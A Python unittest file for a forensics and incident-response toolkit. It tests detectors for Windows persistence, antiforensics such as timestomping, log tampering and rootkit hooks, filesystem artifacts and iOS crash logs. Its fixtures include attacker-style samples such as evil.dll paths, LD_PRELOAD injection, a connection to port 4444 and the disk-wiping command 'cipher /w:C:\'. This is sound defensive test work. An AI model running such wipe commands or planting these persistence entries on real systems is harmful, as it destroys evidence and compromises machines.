        self.assertIn("debugger_set", result["entries"][1]["reasons"])

    def test_parse_ifeo_entries_sem_imagem(self):
        with self.assertRaises(ValidationError):
            win.parse_ifeo_entries([{"debugger": "C:\\x.exe"}])

    def test_parse_appinit_dlls(self):
        result = win.parse_appinit_dlls([
            {"dll": "C:\\Windows\\System32\\bom.dll", "load_appinit_dlls": True, "require_signed": True},
            {"dll": "C:\\Temp\\ruim.dll", "load_appinit_dlls": True, "require_signed": False},
        ])
        self.assertEqual(result["count"], 2)
        self.assertTrue(result["load_active"])
        self.assertEqual(result["suspicious_count"], 1)
        self.assertIn("unsigned_load_active", result["dlls"][1]["reasons"])

    def test_parse_winlogon_entries(self):
        result = win.parse_winlogon_entries([
            {"key": "Shell", "value": "explorer.exe"},
            {"key": "Userinit", "value": "C:\\Temp\\evil.exe, userinit.exe"},
            {"key": "Shell", "value": "C:\\Windows\\explorer.exe"},
        ])
        self.assertEqual(result["count"], 3)
        self.assertEqual(result["suspicious_count"], 1)

    def test_parse_lsa_providers(self):
        result = win.parse_lsa_providers([
            {"name": "msv1_0", "dll": "C:\\Windows\\System32\\msv1_0.dll", "type": "authentication_package"},
            {"name": "evil", "dll": "C:\\ProgramData\\evil.dll", "type": "security_package"},
        ])
        self.assertEqual(result["count"], 2)
        self.assertEqual(result["suspicious_count"], 1)

    def test_parse_credential_providers(self):
        result = win.parse_credential_providers([
            {"clsid": "{11111111-1111-1111-1111-111111111111}", "name": "PasswordProvider",
             "dll": "C:\\Windows\\System32\\credui.dll"},
            {"clsid": "{22222222-2222-2222-2222-222222222222}", "name": "Evil",
             "dll": "C:\\Users\\Public\\evil.dll"},
        ])
        self.assertEqual(result["count"], 2)
        self.assertEqual(result["suspicious_count"], 1)

    def test_parse_credential_providers_sem_dll(self):
        with self.assertRaises(ValidationError):
            win.parse_credential_providers([{"clsid": "{11111111-1111-1111-1111-111111111111}"}])

    def test_parse_print_monitors(self):
        result = win.parse_print_monitors([
            {"name": "Standard TCP/IP Port", "driver": "C:\\Windows\\System32\\tcpmon.dll"},
            {"name": "EvilMonitor", "driver": "C:\\Temp\\evil.dll"},
        ])
        self.assertEqual(result["count"], 2)
        self.assertEqual(result["suspicious_count"], 1)

    def test_parse_boot_execute(self):
        result = win.parse_boot_execute([
            {"value": "BootExecute", "programs": ["autocheck autochk *"]},
            {"value": "BootExecute", "programs": ["autocheck autochk *", "C:\\Temp\\evil.exe"]},
        ])
        self.assertEqual(result["count"], 2)
        self.assertEqual(result["suspicious_count"], 1)
        self.assertEqual(result["entries"][1]["unknown_programs"], ["C:\\Temp\\evil.exe"])

    def test_parse_boot_execute_programs_invalido(self):
        with self.assertRaises(ValidationError):
            win.parse_boot_execute([{"value": "BootExecute", "programs": "autocheck"}])


class TestAntiforensics(unittest.TestCase):
    def test_detect_timestomping_criacao_apos_modificacao(self):
        result = af.detect_timestomping([
            {"file_name": "a.txt", "si_creation": 1700000200, "si_modification": 1700000100,
             "fn_creation": 1700000200, "fn_modification": 1700000100},
        ])
        self.assertEqual(result["count"], 1)
        self.assertIn("si_creation_after_modification", result["flagged"][0]["reasons"])
        self.assertEqual(result["flagged"][0]["severity"], "high")

    def test_detect_timestomping_divergencia_fontes(self):
        result = af.detect_timestomping([
            {"file_name": "a.txt", "si_creation": 1700000000, "fn_creation": 1700001000},
        ])
        self.assertEqual(result["count"], 1)
        self.assertIn("creation_diverges_between_sources", result["flagged"][0]["reasons"])

    def test_detect_timestomping_limpo(self):
        result = af.detect_timestomping([
            {"file_name": "a.txt", "si_creation": 1700000000, "si_modification": 1700000100,
             "fn_creation": 1700000000, "fn_modification": 1700000100},
        ])
        self.assertEqual(result["count"], 0)

    def test_detect_timestomping_tolerancia_negativa(self):
        with self.assertRaises(ValidationError):
            af.detect_timestomping([], tolerance_seconds=-1)

    def test_detect_log_tampering_lacuna_e_duplicata(self):
        result = af.detect_log_tampering([
            {"sequence": 1, "timestamp": 1700000000},
            {"sequence": 2, "timestamp": 1700000060},
            {"sequence": 2, "timestamp": 1700000120},
            {"sequence": 5, "timestamp": 1700000180},
        ])
        types = [f["type"] for f in result["findings"]]
        self.assertIn("duplicate_sequence", types)
        self.assertIn("sequence_gap", types)
        self.assertTrue(result["tampered"])
        gap = [f for f in result["findings"] if f["type"] == "sequence_gap"][0]
        self.assertEqual(gap["missing"], 2)

    def test_detect_log_tampering_salto_tempo(self):
        result = af.detect_log_tampering([
            {"sequence": 1, "timestamp": 1700000000},
            {"sequence": 2, "timestamp": 1700007200},
        ])
        self.assertIn("time_jump", [f["type"] for f in result["findings"]])

    def test_detect_log_tampering_limpo(self):
        result = af.detect_log_tampering([
            {"sequence": 1, "timestamp": 1700000000},
            {"sequence": 2, "timestamp": 1700000060},
        ])
        self.assertEqual(result["count"], 0)
        self.assertFalse(result["tampered"])

    def test_detect_log_tampering_sem_sequencia(self):
        with self.assertRaises(ValidationError):
            af.detect_log_tampering([{"timestamp": 1}])

    def test_detect_history_truncation(self):
        result = af.detect_history_truncation([
            {"source": "bash", "entries": 500, "size_bytes": 20000, "expected_entries": 500},
            {"source": "zsh", "entries": 0, "size_bytes": 0, "expected_entries": 300},
            {"source": "chrome", "entries": 10, "size_bytes": 5000, "expected_entries": 500},
        ])
        self.assertEqual(result["count"], 2)
        sources = [f["source"] for f in result["flagged"]]
        self.assertEqual(sources, ["zsh", "chrome"])

    def test_detect_history_truncation_entrada_invalida(self):
        with self.assertRaises(ValidationError):
            af.detect_history_truncation([{"source": "bash"}])

    def test_detect_secure_deletion(self):
        result = af.detect_secure_deletion([
            {"kind": "tool", "name": "sdelete.exe", "detail": "prefetch presente"},
            {"kind": "command", "name": "cmd", "detail": "cipher /w:C:\\"},
            {"kind": "usn_burst", "name": "usn", "detail": "rajada", "delete_count": 500},
            {"kind": "tool", "name": "notepad.exe", "detail": "nada"},
        ])
        self.assertEqual(result["count"], 3)

    def test_detect_hidden_files(self):
        result = af.detect_hidden_files([
            {"name": "normal.txt"},
            {"name": ".oculto", "hidden": True},
            {"name": "truque. ", "has_ads": True},
            {"name": "C:\\Windows\\System32\\kernel32.dll", "system": True},
        ])
        self.assertEqual(result["count"], 3)

    def test_detect_hidden_files_sem_nome(self):
        with self.assertRaises(ValidationError):
            af.detect_hidden_files([{"hidden": True}])

    def test_detect_hidden_users(self):
        result = af.detect_hidden_users(
            [{"name": "admin", "rid": 500}, {"name": "suporte$", "rid": 1001},
             {"name": "fantasma", "rid": 200000, "hidden": True}],
            [{"name": "admin", "rid": 500}, {"name": "suporte$", "rid": 1001}],
        )
        names = [f["name"] for f in result["flagged"]]
        self.assertIn("suporte$", names)
        self.assertIn("fantasma", names)
        self.assertNotIn("admin", names)

    def test_detect_hidden_users_sam_extra(self):
        result = af.detect_hidden_users(
            [{"name": "admin", "rid": 500}],
            [{"name": "admin", "rid": 500}, {"name": "sombra", "rid": 1002}],
        )
        self.assertEqual(result["count"], 1)
        self.assertIn("missing_from_registry", result["flagged"][0]["reasons"])

    def test_detect_hidden_processes(self):
        result = af.detect_hidden_processes({
            "ps": [1, 2, 3, 4],
            "proc": [1, 2, 3],
            "syscalls": [1, 2, 3, 4],
        })
        self.assertEqual(result["count"], 1)
        self.assertEqual(result["hidden"][0]["pid"], 4)
        self.assertEqual(result["hidden"][0]["missing_from"], ["proc"])

    def test_detect_hidden_processes_fontes_vazias(self):
        with self.assertRaises(ValidationError):
            af.detect_hidden_processes({})

    def test_detect_hidden_network(self):
        result = af.detect_hidden_network({
            "ss": ["10.0.0.1:80->93.184.216.34:443/tcp"],
            "proc_net": ["10.0.0.1:80->93.184.216.34:443/tcp", "10.0.0.1:1234->1.2.3.4:4444/tcp"],
            "pcap": ["10.0.0.1:80->93.184.216.34:443/tcp"],
        })
        self.assertEqual(result["count"], 1)
        self.assertIn("1.2.3.4", result["hidden"][0]["connection"])

    def test_detect_ads_hidden_data(self):
        result = af.detect_ads_hidden_data([
            {"path": "C:\\a.txt", "stream": "Zone.Identifier", "size_bytes": 26},
            {"path": "C:\\b.txt", "stream": "dados", "size_bytes": 2 * 1024 * 1024},
            {"path": "C:\\c.txt", "stream": "x.exe", "size_bytes": 100},
        ])
        self.assertEqual(result["count"], 2)

    def test_detect_encrypted_containers(self):
        result = af.detect_encrypted_containers([
            {"name": "doc.txt", "size_bytes": 100},
            {"name": "cofre.hc", "size_bytes": 50 * 1024 * 1024},
            {"name": "disco.img", "size_bytes": 100 * 1024 * 1024, "header": b"LUKS\xba\xbe" + b"\x00" * 100},
            {"name": "aleatorio.bin", "size_bytes": 5 * 1024 * 1024,
             "entropy": 7.9},
        ])
        self.assertEqual(result["count"], 3)

    def test_detect_encrypted_containers_sem_nome(self):
        with self.assertRaises(ValidationError):
            af.detect_encrypted_containers([{"size_bytes": 10}])

    def test_detect_steganography_lsb_aleatorio(self):
        import os
        data = os.urandom(4096)
        result = af.detect_steganography_lsb(data)
        self.assertEqual(result["bytes_analyzed"], 4096)
        self.assertAlmostEqual(result["lsb_one_ratio"], 0.5, delta=0.1)

    def test_detect_steganography_lsb_constante(self):
        result = af.detect_steganography_lsb(b"\x00" * 4096)
        self.assertFalse(result["suspicious"])
        self.assertEqual(result["verdict"], "no_lsb_anomaly")

    def test_detect_steganography_lsb_curto(self):
        with self.assertRaises(ValidationError):
            af.detect_steganography_lsb(b"\x00" * 10)

    def test_detect_rootkit_indicators(self):
        result = af.detect_rootkit_indicators([
            {"type": "hidden_process", "detail": "pid 999"},
            {"type": "hidden_file", "detail": "/tmp/.x"},
            {"type": "kernel_hook", "detail": "syscall read"},
        ])
        self.assertEqual(result["score"], 8)
        self.assertEqual(result["severity"], "high")

    def test_detect_rootkit_indicators_vazio(self):
        result = af.detect_rootkit_indicators([])
        self.assertEqual(result["severity"], "none")
        self.assertEqual(result["score"], 0)

    def test_detect_bootkit_indicators(self):
        result = af.detect_bootkit_indicators([
            {"kind": "mbr", "signature": "windows"},
            {"kind": "efi_file", "name": "bootmgfw.efi", "signed": True},
            {"kind": "efi_file", "name": "malware.efi", "signed": False},
            {"kind": "secure_boot", "enabled": False},
            {"kind": "boot_entry", "loader": "desconhecido.bin"},
        ])
        self.assertEqual(result["count"], 3)

    def test_detect_ld_preload(self):
        result = af.detect_ld_preload({
            "PATH": "/usr/bin:/bin",
            "LD_PRELOAD": "/tmp/evil.so",
            "LD_LIBRARY_PATH": "/home/alvo/libs:/usr/lib",
        })
        self.assertEqual(result["count"], 2)
        self.assertTrue(result["ld_preload_set"])
        variables = [f["variable"] for f in result["flagged"]]
        self.assertIn("LD_PRELOAD", variables)
        self.assertIn("LD_LIBRARY_PATH", variables)

    def test_detect_ld_preload_lista(self):
        result = af.detect_ld_preload(["DYLD_INSERT_LIBRARIES=/tmp/x.dylib", "HOME=/root"])
        self.assertEqual(result["count"], 1)
        self.assertTrue(result["dyld_insert_set"])

    def test_detect_ld_preload_limpo(self):
        result = af.detect_ld_preload({"PATH": "/usr/bin"})
        self.assertEqual(result["count"], 0)

    def test_detect_ld_preload_formato_invalido(self):
        with self.assertRaises(ValidationError):
            af.detect_ld_preload(["SEM_IGUAL"])

    def test_detect_kernel_hooks(self):
        result = af.detect_kernel_hooks([
            {"table": "syscall", "entry": "read", "address": 0xFFFFFFFF81000000, "module": "kernel", "expected_module": "kernel"},
            {"table": "syscall", "entry": "open", "address": 0x7F0000000000, "module": "evilmod", "expected_module": "kernel"},
            {"table": "syscall", "entry": "write", "address": 0, "module": "kernel", "expected_module": "kernel"},
        ])
        self.assertEqual(result["count"], 2)
        reasons = [r for f in result["flagged"] for r in f["reasons"]]
        self.assertIn("module_mismatch", reasons)
        self.assertIn("null_address", reasons)

    def test_detect_kernel_hooks_sem_tabela(self):
        with self.assertRaises(ValidationError):
            af.detect_kernel_hooks([{"entry": "read"}])


class TestFsStructures(unittest.TestCase):
    def test_parse_volume_shadow_copies_texto(self):
        text = (
            "Shadow Copy ID: {11111111-1111-1111-1111-111111111111}\n"
            "   Original Volume: (C:)\\\\?\\Volume{aaaa}\n"
            "   Shadow Copy Volume: \\\\?\\GLOBALROOT\\Device\\HarddiskVolumeShadowCopy1\n"
            "   Provider: Microsoft Software Shadow Copy provider 1.0\n"
            "   Creation Time: 01/01/2024 00:00:00\n"
            "\n"
            "Shadow Copy ID: {22222222-2222-2222-2222-222222222222}\n"
            "   Original Volume: (D:)\\\\?\\Volume{bbbb}\n"
            "   Creation Time: 02/01/2024 00:00:00\n"
        )
        result = fss.parse_volume_shadow_copies(text)
        self.assertEqual(result["count"], 2)
        self.assertEqual(result["shadow_copies"][0]["volume"], "(C:)\\\\?\\Volume{aaaa}")
        self.assertEqual(result["shadow_copies"][1]["shadow_volume"], None)

    def test_parse_volume_shadow_copies_dicts(self):
        result = fss.parse_volume_shadow_copies([
            {"shadow_id": "abc", "volume": "C:", "files": ["a.txt", "b.txt"]},
        ])
        self.assertEqual(result["shadow_copies"][0]["file_count"], 2)

    def test_parse_volume_shadow_copies_sem_id(self):
        with self.assertRaises(ValidationError):
            fss.parse_volume_shadow_copies([{"volume": "C:"}])

    def test_parse_restore_points_texto(self):
        result = fss.parse_restore_points(
            "1 | Ponto inicial | 2024-01-01 00:00:00 | SYSTEM\n"
            "2 | Antes da atualização | 2024-01-02 00:00:00 | MANUAL\n"
        )
        self.assertEqual(result["count"], 2)
        self.assertEqual(result["restore_points"][1]["type"], "MANUAL")

    def test_parse_restore_points_linha_invalida(self):
        with self.assertRaises(ValidationError):
            fss.parse_restore_points("linha sem numero | x\n")

    def test_parse_recycle_bin_items_bytes(self):
        data = recycle_i_file("C:\\Users\\alvo\\doc.txt", 1234, FILETIME_2024)
        result = fss.parse_recycle_bin_items(data)
        self.assertEqual(result["count"], 1)
        self.assertEqual(result["items"][0]["original_path"], "C:\\Users\\alvo\\doc.txt")
        self.assertEqual(result["items"][0]["original_size"], 1234)
        self.assertTrue(result["items"][0]["deleted_at"].startswith("2024-01-01"))

    def test_parse_recycle_bin_items_dicts(self):
        result = fss.parse_recycle_bin_items([
            {"original_path": "C:\\a.txt", "original_size": 10, "deleted_at": "2024-01-01T00:00:00Z"},
            {"data": recycle_i_file("D:\\b.txt", 20, FILETIME_2024), "recycle_name": "$RABCDEF.txt"},
        ])
        self.assertEqual(result["count"], 2)
        self.assertEqual(result["total_bytes"], 30)
        self.assertEqual(result["items"][1]["recycle_name"], "$RABCDEF.txt")

    def test_parse_recycle_bin_items_curto(self):
        with self.assertRaises(ValidationError):
            fss.parse_recycle_bin_items(b"\x00" * 10)

    def test_parse_thumbcache_entries(self):
        data = cmmm_block(0x1111111111111111, 100) + b"\x00" * 16 + cmmm_block(0x2222222222222222, 200)
        result = fss.parse_thumbcache_entries(data)
        self.assertEqual(result["count"], 2)
        self.assertEqual(result["total_data_bytes"], 300)
        self.assertEqual(result["entries"][0]["hash"], "0x1111111111111111")

    def test_parse_thumbcache_entries_sem_cmmm(self):
        with self.assertRaises(ValidationError):
            fss.parse_thumbcache_entries(b"\x00" * 100)

    def test_parse_icon_cache_entries(self):
        data = cmmm_block(0xAAAAAAAAAAAAAAAA, 64)
        result = fss.parse_icon_cache_entries(data)
        self.assertEqual(result["count"], 1)
        self.assertEqual(result["entries"][0]["data_size"], 64)

    def test_parse_icon_cache_entries_vazio(self):
        with self.assertRaises(ValidationError):
            fss.parse_icon_cache_entries(b"")


class TestMobileDiagnostics(unittest.TestCase):
    PANIC_LOG = (
        "panicString: \"Kernel panic - watchdog timeout\"\n"
        "\"bug_type\":\"210\"\n"
        "\"os_version\":\"iPhone OS 17.2 (21C62)\"\n"
        "Kernel version: Darwin Kernel Version 23.2.0\n"
        "Process: kernel_task\n"
        "Uptime: 123456 seconds\n"
        "last loaded kext at 12345:\n"
        "0xffffff8001234000 com.apple.driver.AppleHDA 1.0\n"
    )

    JETSAM_LOG = (
        "Process: Safari\n"
        "Reason: highwater-mark\n"
        "rpages: 65536\n"
        "pages: 1048576 KB\n"
        "largest processes:\n"
        "Safari 65536\n"
        "Mail 32768\n"
    )

    def test_parse_ios_panic_logs(self):
        result = mob.parse_ios_panic_logs(self.PANIC_LOG)
        self.assertEqual(result["cause"], "watchdog")
        self.assertEqual(result["bug_type"], "210")
        self.assertEqual(result["process"], "kernel_task")
        self.assertEqual(result["uptime_seconds"], 123456)
        self.assertEqual(result["os_version"], "iPhone OS 17.2 (21C62)")
        self.assertEqual(len(result["last_loaded_kexts"]), 1)

    def test_parse_ios_panic_logs_termico(self):
        result = mob.parse_ios_panic_logs("panicString: \"thermal trap\"\nKernel version: Darwin 23.0\n")
        self.assertEqual(result["cause"], "thermal")

    def test_parse_ios_panic_logs_sem_campos(self):
        with self.assertRaises(ValidationError):
            mob.parse_ios_panic_logs("texto qualquer sem campos\n")

    def test_parse_ios_panic_logs_vazio(self):
        with self.assertRaises(ValidationError):
            mob.parse_ios_panic_logs("   ")

    def test_parse_ios_jetsam_logs(self):
        result = mob.parse_ios_jetsam_logs(self.JETSAM_LOG)
        self.assertEqual(result["process"], "Safari")
        self.assertEqual(result["reason"], "highwater-mark")
        self.assertEqual(result["rpages"], 65536)
        self.assertEqual(result["memory_mb"], 1024.0)
        self.assertEqual(result["largest_count"], 2)
        self.assertEqual(result["largest_processes"][0]["process"], "Safari")

    def test_parse_ios_jetsam_logs_sem_campos(self):
        with self.assertRaises(ValidationError):
            mob.parse_ios_jetsam_logs("nada aqui\n")


if __name__ == "__main__":
    unittest.main()
